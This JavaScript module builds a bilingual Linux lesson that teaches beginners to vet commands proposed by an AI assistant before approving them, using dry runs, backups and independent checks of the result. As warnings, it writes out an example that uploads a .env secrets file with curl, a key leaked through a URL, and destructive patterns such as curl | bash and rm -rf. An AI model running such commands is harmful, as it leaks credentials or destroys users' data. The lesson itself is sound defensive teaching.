/** 18.4 — Năm câu hỏi trước khi cho chạy; dấu hiệu nguy hiểm và cách chạy thử an toàn; tự kiểm kết quả không dựa vào lời AI. */
import { b, bai, bang, bay, chay, cl, dong, ma, the, thucHanh, thuatNgu, tomTat, tuKiem } from './_chung.mjs';

export default bai({
  so: '18.4', slug: 'lnx-18-4-nam-cau-hoi',
  ten: ['Five questions before you say yes', 'Năm câu hỏi trước khi gật đầu'],
  moTa: 'Đọc hay ghi, đụng vào đâu, quay lại được không, có gửi gì ra ngoài, làm sao biết đúng; bảng dấu hiệu nguy hiểm kèm cách chạy thử an toàn; tự kiểm kết quả mà không dựa vào lời AI.',
  L: (t) => `
<h2>${t('Five questions before you say yes', 'Năm câu hỏi trước khi gật đầu')}</h2>
<p class="lead">${t('You can read the command now. But reading takes time, and the AI asks thirty times a day. After the tenth question everybody just presses “y”. So you need something short: five questions that fit on a sticky note, and a rule for when you may answer quickly.', 'Giờ bạn đọc được lệnh rồi. Nhưng đọc thì tốn thời gian, mà AI hỏi ba mươi lần một ngày. Tới lần thứ mười thì ai cũng bấm “y” cho xong. Vì vậy bạn cần thứ gì ngắn gọn: năm câu hỏi vừa một tờ giấy nhớ, và một quy tắc cho biết lúc nào được trả lời nhanh.')}</p>

<h3>${t('Lending your motorbike', 'Cho mượn xe máy')}</h3>
<p>${t('A friend wants to borrow your motorbike. You do not ask about the engine. You ask: just looking or riding? Where to? If it gets a scratch, can it be repaired? Are you taking somebody along that I do not know? And how will I know that it is back in good order? Five questions, ten seconds. For the bicycle bell you ask nothing at all.', 'Bạn bè hỏi mượn xe máy. Bạn không hỏi về động cơ. Bạn hỏi: ngồi thử hay chạy đi? Đi đâu? Trầy xước thì sửa được không? Có chở ai mình không quen không? Và làm sao biết xe về còn nguyên? Năm câu, mười giây. Còn nếu bạn ấy chỉ mượn cái chuông xe đạp thì chẳng cần hỏi gì.')}</p>
${dong(
    [t('Does it read or write?', 'Đọc hay ghi?'), t('Only reading: say yes and go on. That is most of the thirty questions.', 'Chỉ đọc: gật đầu rồi đi tiếp. Phần lớn trong ba mươi lần là loại này.')],
    [t('What does it touch?', 'Đụng vào đâu?'), t('Which files, which folder, which computer?', 'File nào, thư mục nào, máy nào?')],
    [t('Can I take it back?', 'Quay lại được không?'), t('Git, a copy, a backup? If not, get one first.', 'Có Git, có bản sao, có sao lưu không? Chưa có thì tạo trước.')],
    [t('Does anything leave?', 'Có gửi gì ra ngoài không?'), t('Data, passwords, messages, money. What is outside does not come back.', 'Dữ liệu, mật khẩu, tin nhắn, tiền. Đã ra ngoài là không lấy lại được.')],
    [t('How will I know it is right?', 'Làm sao biết đúng?'), t('Decide <em>before</em> it runs what you will look at afterwards.', 'Quyết <em>trước khi</em> chạy: lát nữa mình sẽ nhìn vào đâu.')])}

<h3>${t('Question 1: read or write?', 'Câu 1: đọc hay ghi?')}</h3>
${bang([t('Only reads', 'Chỉ đọc'), t('Writes, can be taken back with Git', 'Có ghi, trả lại được bằng Git'), t('Deletes, sends, or changes the system', 'Xoá, gửi đi, hoặc đổi hệ thống')], [
    ['<code>ls cat head tail grep wc diff du</code>', '<code>mkdir touch cp</code>', '<code>rm mv</code> · <code>&gt;</code> · <code>find -delete</code>'],
    ['<code>git status log diff show</code>', '<code>git add commit switch</code>', '<code>git push --force</code> · <code>reset --hard</code> · <code>clean -fd</code>'],
    ['<code>ps top lsof</code>', '<code>npm run format</code>', '<code>kill pkill sudo chmod -R</code>'],
    ['<code>docker ps logs</code>', '<code>npm install</code> *', '<code>docker compose down -v</code> · <code>system prune</code>'],
    ['<code>curl http://…</code> *', '', '<code>curl -X POST -F -d</code> · <code>ssh scp rsync</code>'],
  ])}
<p>${t('Two stars, two small prints. <code>npm install</code> may run scripts that belong to the packages it downloads. And a plain <code>curl</code> also sends something: the address itself. <code>curl "http://example.com/?khoa=$API_KEY"</code> gives your key away although it only “reads”.', 'Hai dấu sao, hai dòng chữ nhỏ. <code>npm install</code> có thể chạy các script đi kèm gói nó tải về. Còn <code>curl</code> trơn cũng gửi đi một thứ: chính cái địa chỉ. <code>curl "http://example.com/?khoa=$API_KEY"</code> là đưa khoá của bạn cho người ta, dù trông như chỉ “đọc”.')}</p>
${cl('ok', t('<strong>The quick rule.</strong> A command from the left column, in your project folder, without <code>&gt;</code>: yes, without further questions. Keep your attention for the right column.', '<strong>Quy tắc nhanh.</strong> Lệnh ở cột trái, chạy trong thư mục dự án, không có dấu <code>&gt;</code>: gật đầu, khỏi hỏi thêm. Hãy để dành sự chú ý cho cột bên phải.'))}

<h3>${t('Question 2: what does it touch? Look first', 'Câu 2: đụng vào đâu? Nhìn trước đã')}</h3>
<p>${t('Nearly every dangerous command has a harmless twin that shows the target. Replace <code>rm</code> by <code>ls</code>:', 'Gần như lệnh nguy hiểm nào cũng có một người anh em vô hại chỉ cho xem mục tiêu. Thay <code>rm</code> bằng <code>ls</code>:')}</p>
${chay('4-ls')}
<p>${t('Three files, and one of them is a report (<code>bao cao.log</code>) that you wanted to keep. You found out before it was gone.', 'Ba file, và một trong số đó là bản báo cáo (<code>bao cao.log</code>) bạn muốn giữ. Bạn biết trước khi nó mất.')}</p>
<p>${t('Behind <code>xargs</code>, put <code>echo</code> in front of the inner command. The line then prints it instead of running it:', 'Sau <code>xargs</code> thì chèn <code>echo</code> trước lệnh bên trong. Khi đó nó in ra lệnh chứ không chạy:')}</p>
${chay('4-echo')}
<p>${t('The AI wanted to delete the built file. The search also found the source: <code>./src/a.js</code>.', 'AI định xoá file đã build. Nhưng phép tìm trúng luôn file nguồn: <code>./src/a.js</code>.')}</p>
<p>${t('Many programs have the rehearsal built in. The flag is mostly called <code>-n</code> or <code>--dry-run</code>:', 'Nhiều chương trình có sẵn chế độ diễn tập. Cờ thường tên là <code>-n</code> hoặc <code>--dry-run</code>:')}</p>
${chay('4-clean')}
${bay(t('Trap: <code>-n</code> does not mean the same everywhere.', 'Bẫy: <code>-n</code> không phải ở đâu cũng nghĩa như vậy.'), t('In <code>git clean</code>, <code>rsync</code> and <code>make</code> it means “only pretend”. In <code>head -n 5</code> it is a number, in <code>mv -n</code> “do not overwrite”, and <code>rm</code> has no rehearsal at all. Look it up in <code>man</code> before you rely on it.', 'Ở <code>git clean</code>, <code>rsync</code>, <code>make</code> thì nó là “chỉ giả vờ làm”. Ở <code>head -n 5</code> nó là con số, ở <code>mv -n</code> là “không ghi đè”, còn <code>rm</code> thì không có chế độ diễn tập. Tra <code>man</code> rồi hãy dựa vào nó.'))}

<h3>${t('Question 3: can I take it back?', 'Câu 3: quay lại được không?')}</h3>
<p>${t('A copy costs one second. Then you can compare, and you see more than you expected:', 'Chép một bản chỉ mất một giây. Có bản đó thì so được, và bạn thấy nhiều hơn mình tưởng:')}</p>
${chay('4-sao')}
<p>${t('You wanted to change the port. The number 3000 was also the number of copies, and now there are 8080 of them. The command “worked”, exit code and all. Only the comparison shows the mistake.', 'Bạn chỉ định đổi cổng. Nhưng 3000 cũng là số bản sao, và giờ thành 8080 bản. Lệnh vẫn “chạy được”, mã thoát vẫn đẹp. Chỉ có phép so mới lộ ra chỗ sai.')}</p>
<p>${t('For something bigger, let it run in a copy of the whole folder:', 'Việc lớn hơn thì cho chạy trong một bản chép của cả thư mục:')}</p>
${chay('4-nhap')}
<p>${t('The first list is the scratch folder after the experiment, the second one your real folder: <code>anh</code> is still there. Look at the <code>&&</code> between the copy and the <code>cd</code>. It is important: without it, a failed copy would leave you in the real folder, and the next line would delete there. For programs that you do not trust, a container is the stronger scratch folder, because it cannot see your home at all.', 'Danh sách đầu là thư mục nháp sau khi thử, danh sách sau là thư mục thật: <code>anh</code> vẫn còn. Nhìn dấu <code>&&</code> giữa lệnh chép và lệnh <code>cd</code>. Nó quan trọng: không có nó thì khi chép hỏng, bạn vẫn đứng ở thư mục thật, và dòng sau sẽ xoá ngay ở đó. Với chương trình bạn không tin, container là thư mục nháp chắc chắn hơn, vì nó hoàn toàn không thấy thư mục nhà của bạn.')}</p>

<h3>${t('Question 4: does anything leave?', 'Câu 4: có gửi gì ra ngoài không?')}</h3>
<p>${t('Search the line for three things: an address (<code>http</code>, <code>@</code>, a host name), a word for sending (<code>-F</code>, <code>-d</code>, <code>--data</code>, <code>scp</code>, <code>push</code>), and a secret (<code>.env</code>, <code>id_</code>, <code>token</code>, <code>$…KEY</code>). One of them is normal. All three together are a clear no.', 'Tìm trong dòng lệnh ba thứ: một địa chỉ (<code>http</code>, <code>@</code>, tên máy), một chữ để gửi (<code>-F</code>, <code>-d</code>, <code>--data</code>, <code>scp</code>, <code>push</code>), và một bí mật (<code>.env</code>, <code>id_</code>, <code>token</code>, <code>$…KEY</code>). Có một thứ là bình thường. Có đủ cả ba thì dứt khoát không.')}</p>
${ma('curl -s -F "file=@.env" http://example.com/kiem-tra     # du ca ba: KHONG')}
<p>${t('Did a key leave by mistake? Do not hope that nobody saw it. Create a new one and switch the old one off. That takes five minutes.', 'Lỡ để lộ khoá rồi? Đừng hy vọng là chưa ai thấy. Tạo khoá mới và tắt khoá cũ. Chỉ mất năm phút.')}</p>

<h3>${t('Danger signs, and the safe way to try', 'Dấu hiệu nguy hiểm, và cách thử an toàn')}</h3>
${bang([t('You see', 'Bạn thấy'), t('What can happen', 'Chuyện có thể xảy ra'), t('First do this', 'Làm thế này trước')], [
    ['<code>rm -rf "$X/…"</code>', t(`X is empty, and the path begins at the root: ${b('lnx-0-6-bat-dau-khi-khong-co', 'the Steam story')}`, `X rỗng, và đường dẫn bắt đầu từ gốc: ${b('lnx-0-6-bat-dau-khi-khong-co', 'chuyện của Steam')}`), t('<code>echo "[$X]"</code>, then <code>ls</code> instead of <code>rm -rf</code>', '<code>echo "[$X]"</code>, rồi <code>ls</code> thay cho <code>rm -rf</code>')],
    [t('<code>rm</code> with a space in the path', '<code>rm</code> có dấu cách trong đường dẫn'), t('two targets instead of one', 'một mục tiêu thành hai'), '<code>printf \'[%s]\\n\' …</code>'],
    ['<code>&gt; ten-file</code>', t('an existing file becomes empty', 'file có sẵn bị làm trống'), t('<code>ls -l ten-file</code>, or write to a new name', '<code>ls -l ten-file</code>, hoặc ghi ra tên mới')],
    ['<code>find … -delete</code> · <code>xargs rm</code>', t('it finds more than you think', 'nó tìm trúng nhiều hơn bạn tưởng'), t('the same line without <code>-delete</code>, or with <code>echo</code>', 'cùng dòng đó, bỏ <code>-delete</code>, hoặc thêm <code>echo</code>')],
    ['<code>git reset --hard</code> · <code>git checkout -- .</code> · <code>git clean -fd</code>', t('work that was never committed is gone', 'phần chưa commit mất hẳn'), '<code>git status</code>, <code>git stash -u</code>'],
    ['<code>git push --force</code>', t('overwrites the work of the others', 'ghi đè lên bài của người khác'), t('ask why. If really needed: <code>--force-with-lease</code>', 'hỏi vì sao. Thật sự cần thì dùng <code>--force-with-lease</code>')],
    ['<code>curl … | bash</code>', t('runs what nobody has read', 'chạy thứ chưa ai đọc'), t('download, read, then run', 'tải về, đọc, rồi mới chạy')],
    ['<code>sudo …</code>', t('no lock holds any more', 'không ổ khoá nào còn tác dụng'), t(`which file, whose is it? ${b('lnx-4-5-chan-doan-permission-denied', 'lesson 4.5')}`, `file nào, của ai? ${b('lnx-4-5-chan-doan-permission-denied', 'bài 4.5')}`)],
    ['<code>chmod -R 777</code>', t('everybody may change everything', 'ai cũng sửa được mọi thứ'), t('<code>ls -l</code>, then change one file only', '<code>ls -l</code>, rồi chỉ đổi đúng một file')],
    ['<code>pkill -f node</code>', t('also ends the programs of your other projects', 'dừng luôn cả chương trình của dự án khác'), t('<code>lsof -i :3000</code>, then end only that number', '<code>lsof -i :3000</code>, rồi chỉ dừng đúng số đó')],
    ['<code>docker compose down -v</code> · <code>docker volume rm</code>', t('<code>-v</code> deletes the database with it', '<code>-v</code> xoá luôn cơ sở dữ liệu'), t('leave out <code>-v</code>; <code>docker volume ls</code>', 'bỏ <code>-v</code>; <code>docker volume ls</code>')],
    ['<code>ssh</code> · <code>--prod</code> · <code>DATABASE_URL=…</code>', t('the wrong computer, the real data', 'sai máy, dữ liệu thật'), t('<code>hostname</code>; read the address aloud', '<code>hostname</code>; đọc to cái địa chỉ lên')],
    ['<code>--yes</code> · <code>--force</code> · <code>--no-verify</code>', t('somebody has switched off a question or a check', 'có người đã tắt một câu hỏi hoặc một chốt kiểm'), t('run it without this flag and read what it asks', 'chạy bản không có cờ đó và đọc xem nó hỏi gì')],
  ])}

<h3>${t('Question 5: is it right? Do not ask the one who did it', 'Câu 5: đúng chưa? Đừng hỏi người vừa làm')}</h3>
<p>${t('The AI writes: “Done. I changed the port and cleaned up.” That is a sentence, not a proof. It may be true, half true, or a guess. Ask the computer, not the AI:', 'AI viết: “Xong rồi. Tôi đã đổi cổng và dọn dẹp.” Đó là một câu nói, không phải bằng chứng. Nó có thể đúng, đúng một nửa, hoặc chỉ là đoán. Hãy hỏi máy, đừng hỏi AI:')}</p>
${chay('4-kiem')}
<p>${t('The port was changed, yes. But “cleaned up” meant that <code>b.txt</code> was deleted (<code>D</code>). Three commands, five seconds, and you know more than the report says. To get the file back: <code>git restore b.txt</code>.', 'Cổng thì đổi rồi, đúng. Nhưng “dọn dẹp” có nghĩa là xoá <code>b.txt</code> (chữ <code>D</code>). Ba lệnh, năm giây, và bạn biết nhiều hơn bản báo cáo. Lấy lại file: <code>git restore b.txt</code>.')}</p>
<p>${t('An exit code of 0 is not a proof either. It says that the program was satisfied, not that you should be. Five files are joined here, everything looks fine:', 'Mã thoát 0 cũng chưa phải bằng chứng. Nó nói chương trình thấy ổn, chứ không nói bạn nên thấy ổn. Ở đây ghép năm file, trông mọi thứ đều đẹp:')}</p>
${chay('4-dem')}
<p>${t('Five files with one line each should give five lines. There are four. One file was empty, and no program calls that an error. You only notice it if you knew the number <em>before</em>. That is why question 5 comes before the command runs.', 'Năm file, mỗi file một dòng thì phải ra năm dòng. Ở đây có bốn. Một file bị rỗng, và không chương trình nào coi đó là lỗi. Bạn chỉ nhận ra nếu <em>trước đó</em> đã biết con số phải ra. Vì vậy câu 5 phải hỏi trước khi chạy.')}</p>
${bang([t('Kind of work', 'Loại việc'), t('Proof that does not come from the AI', 'Bằng chứng không đến từ AI')], [
    [t('Changed files', 'Sửa file'), '<code>git diff</code>, <code>git status --short</code>'],
    [t('Deleted or moved', 'Xoá hay chuyển chỗ'), t('count before and after: <code>ls | wc -l</code>, <code>du -sh</code>', 'đếm trước và sau: <code>ls | wc -l</code>, <code>du -sh</code>')],
    [t('Fixed a bug', 'Sửa lỗi'), t('do yourself what failed before; run the tests yourself', 'tự làm lại đúng việc đã hỏng; tự chạy test')],
    [t('Processed data', 'Xử lý dữ liệu'), t('number of lines, and look at three of them with your own eyes', 'đếm số dòng, và tự nhìn tận mắt ba dòng')],
    [t('Started a server', 'Bật máy chủ'), '<code>curl -i http://127.0.0.1:3000</code>, <code>lsof -i :3000</code>'],
    [t('Deployed', 'Deploy'), t('open the page in a private window', 'mở trang đó bằng cửa sổ ẩn danh')],
  ])}

<h3>${t('Fill in the note once', 'Điền thử tờ giấy nhớ một lần')}</h3>
<p>${t('The AI proposes:', 'AI đề nghị:')} <code>find . -name "*.log" -mtime +7 -delete</code></p>
${bang([t('Question', 'Câu hỏi'), t('Answer', 'Trả lời')], [
    [t('Read or write?', 'Đọc hay ghi?'), t('Deletes (<code>-delete</code>).', 'Xoá (<code>-delete</code>).')],
    [t('What does it touch?', 'Đụng vào đâu?'), t('<code>.</code> = here and everything below. Where is here? <code>pwd</code>. Files older than 7 days whose name ends in .log.', '<code>.</code> = ở đây và mọi thứ bên dưới. Ở đây là đâu? <code>pwd</code>. File cũ hơn 7 ngày có tên kết thúc bằng .log.')],
    [t('Can I take it back?', 'Quay lại được không?'), t('No. Logs are usually not in Git.', 'Không. File log thường không nằm trong Git.')],
    [t('Does anything leave?', 'Có gửi gì đi không?'), t('No.', 'Không.')],
    [t('How will I know?', 'Làm sao biết đúng?'), t('Run it first without <code>-delete</code> and count the names. Afterwards the same line must show nothing.', 'Chạy trước bản không có <code>-delete</code> và đếm số tên. Chạy xong, cũng dòng đó phải không ra gì.')],
  ])}
<p>${t('Decision: first the version without <code>-delete</code>, then yes. You did not refuse the AI. You changed the order.', 'Quyết định: chạy bản không có <code>-delete</code> trước, rồi mới gật đầu. Bạn không từ chối AI. Bạn chỉ đổi thứ tự.')}</p>

<h3>${t('It already ran, and it was wrong', 'Lỡ chạy rồi, mà lại sai')}</h3>
${dong(
    [t('Stop', 'Dừng'), t('<code>Ctrl-C</code>. Then hands off: every further command can overwrite what might still be saved.', '<code>Ctrl-C</code>. Rồi bỏ tay ra: lệnh nào chạy thêm cũng có thể ghi đè lên thứ còn cứu được.')],
    [t('Look', 'Nhìn'), t('<code>git status</code>, <code>git diff</code>, <code>ls -la</code>. Only reading.', '<code>git status</code>, <code>git diff</code>, <code>ls -la</code>. Chỉ đọc thôi.')],
    [t('Take back', 'Lấy lại'), t('<code>git restore FILE</code>, the <code>.bak</code> copy, the backup, the file history of your editor (VS Code: Timeline).', '<code>git restore FILE</code>, bản <code>.bak</code>, bản sao lưu, lịch sử file trong trình soạn thảo (VS Code: Timeline).')],
    [t('Write it down', 'Ghi lại'), t('One line: which command, what was missing in question 2 or 3.', 'Một dòng: lệnh nào, và ở câu 2 hay câu 3 mình đã bỏ sót gì.')])}
${cl('warn', t('Do not let the AI “quickly repair” it while you are still frightened. A second command in a hurry can destroy more than the first one. Look first, then decide.', 'Đừng để AI “sửa nhanh” khi bạn còn đang hoảng. Lệnh thứ hai làm trong lúc vội có thể phá nhiều hơn lệnh thứ nhất. Nhìn trước, rồi mới quyết.'))}

${tuKiem(t, [
    [t('The AI wants to run <code>git diff | head -50</code>. How many of the five questions do you need?', 'AI muốn chạy <code>git diff | head -50</code>. Bạn cần mấy câu trong năm câu?'), t('One. It only reads. Say yes.', 'Một. Nó chỉ đọc. Gật đầu.')],
    [t('<code>npm test</code> prints “42 passed”, says the AI. What do you do?', 'AI nói <code>npm test</code> in ra “42 passed”. Bạn làm gì?'), t('Run it yourself, once, before you hand in the work.', 'Tự chạy một lần trước khi nộp bài.')],
    [t('Which of these can be taken back with Git: <code>rm a.js</code> (committed), <code>rm .env</code> (ignored), <code>git push --force</code>?', 'Cái nào lấy lại được bằng Git: <code>rm a.js</code> (đã commit), <code>rm .env</code> (bị ignore), <code>git push --force</code>?'), t('Only the first one, simply with <code>git restore a.js</code>. Git does not know <code>.env</code>. After a forced push the lost commits have to be searched for in somebody’s copy.', 'Chỉ cái đầu, bằng <code>git restore a.js</code>. Git không biết <code>.env</code> là gì. Còn sau khi push ép, commit bị mất phải đi tìm trong bản của người nào đó.')],
  ])}

${thucHanh(t, '15', `<ol>
<li>${t('Copy the five questions onto a real piece of paper and put it next to the keyboard. Really.', 'Chép năm câu hỏi ra một tờ giấy thật và dán cạnh bàn phím. Làm thật nhé.')}</li>
<li>${t('Create a small Git project:', 'Tạo một dự án Git nhỏ:')}
${ma(`mkdir -p ~/thu-linux/c18/du-an && cd ~/thu-linux/c18/du-an && git init
echo "cong=3000" > cau-hinh.ini; echo "ghi chu" > ghi-chu.txt; touch cu.log moi.log
git add cau-hinh.ini ghi-chu.txt && git commit -m "dau"`)}</li>
<li>${t('The AI proposes this. Fill in the note, do not run it:', 'AI đề nghị dòng này. Điền tờ giấy nhớ, đừng chạy:')} <code>git clean -fd && sed -i.bak 's/3000/8080/' cau-hinh.ini</code></li>
<li>${t('Run only the rehearsal of the first half, <code>git clean -nd</code>. Which files would go? Do you need one of them?', 'Chỉ chạy bản diễn tập của nửa đầu, <code>git clean -nd</code>. File nào sẽ mất? Bạn có cần file nào trong đó không?')}</li>
<li>${t('Now run only the second half, and prove with two commands what has changed.', 'Giờ chỉ chạy nửa sau, rồi chứng minh bằng hai lệnh xem cái gì đã đổi.')}</li></ol>
<p>${t('This is what the rehearsal, the change and the two proofs look like:', 'Bản diễn tập, lần sửa và hai bằng chứng trông như sau:')}</p>
${chay('4-lab')}
<p><strong>${t('Done when:', 'Đạt khi:')}</strong> ${t('you can say why you split the line: the first half has nothing to do with the port, and it would have deleted two files that Git does not know. And you can explain the new file <code>cau-hinh.ini.bak</code>.', 'bạn nói được vì sao mình tách dòng đó ra: nửa đầu chẳng liên quan gì tới cổng, và nó sẽ xoá hai file mà Git không biết tới. Và bạn giải thích được file mới <code>cau-hinh.ini.bak</code> từ đâu ra.')}</p>`)}

${thuatNgu(t, [
    ['Dry run', t('Rehearsal: the program says what it would do.', 'Diễn tập: chương trình nói nó sẽ làm gì, chưa làm.')],
    ['Diff', t('The difference between two versions, line by line.', 'Chỗ khác nhau giữa hai bản, theo từng dòng.')],
    [t('Scratch folder', 'Scratch folder (thư mục nháp)'), t('A copy where nothing can be damaged. <code>mktemp -d</code>', 'Bản chép để phá thoải mái. <code>mktemp -d</code>')],
    [t('Irreversible', 'Irreversible (không quay lại được)'), t('Deleted without a copy, sent, published, paid.', 'Đã xoá mà không có bản sao, đã gửi, đã đăng, đã trả tiền.')],
    [t('Evidence', 'Evidence (bằng chứng)'), t('What the computer shows, not what somebody says.', 'Thứ máy cho thấy, không phải lời ai đó nói.')],
  ])}

${tomTat(t, [
    t('Read or write? Where? Back again? Out? How will I know?', 'Đọc hay ghi? Ở đâu? Quay lại được? Có gửi đi? Sao biết đúng?'),
    t('Only reading, in your folder: a quick yes. Keep your strength for the rest.', 'Chỉ đọc, trong thư mục của bạn: gật nhanh. Để dành sức cho phần còn lại.'),
    t('Nearly every dangerous command has a harmless twin: <code>ls</code>, <code>echo</code>, <code>-n</code>, a copy.', 'Lệnh nguy hiểm nào gần như cũng có người anh em vô hại: <code>ls</code>, <code>echo</code>, <code>-n</code>, một bản sao.'),
    t('Address + sending + secret = no.', 'Địa chỉ + gửi + bí mật = không.'),
    t('“Done” is a sentence. <code>git status</code> and <code>git diff</code> are evidence.', '“Xong rồi” là câu nói. <code>git status</code> và <code>git diff</code> mới là bằng chứng.'),
  ])}

${the('https://git-scm.com/docs/git-clean', '📄', 'git clean', t('Official: why it refuses to work without -f, and what -n does.', 'Trang chính thức: vì sao thiếu -f là nó không chịu làm, và -n làm gì.'))}
${the('https://www.shellcheck.net', '🔎', 'ShellCheck', t('Paste a script, get the classic mistakes: missing quotes, cd without a check.', 'Dán script vào, nó chỉ ra các lỗi kinh điển: thiếu nháy, cd mà không kiểm.'))}
<p class="note-ct">${t(`Next: ${b('lnx-lab-18', 'the lab, ten proposals from an AI')}. Four of them are bad.`, `Bài tiếp: ${b('lnx-lab-18', 'lab, mười lời đề nghị của AI')}. Bốn trong số đó có vấn đề.`)}</p>
`,
});
